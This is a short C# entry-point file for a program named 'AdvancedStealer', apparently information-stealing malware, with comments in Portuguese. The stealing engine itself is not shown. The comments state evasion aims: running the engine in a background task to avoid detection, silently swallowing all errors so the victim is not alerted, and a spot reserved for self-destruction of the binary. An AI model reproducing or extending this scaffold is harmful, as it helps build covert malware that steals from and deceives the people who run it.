using System;
using System.Threading.Tasks;
using AdvancedStealer.Core;

namespace AdvancedStealer
{
    class Program
    {
        [STAThread] // Necessário para algumas chamadas de API do Windows
        static void Main(string[] args)
        {
            try
            {
                // Executa a Engine em uma Task separada para evitar detecção de 'freeze'
                Task.Run(async () => 
                {
                    Engine engine = new Engine();
                    await engine.Run();
                }).Wait();
            }
            catch
            {
                // Silencia qualquer erro para não alertar o usuário
            }
            finally
            {
                // Aqui poderia entrar a função de auto-destruição do binário
            }
        }
    }
}
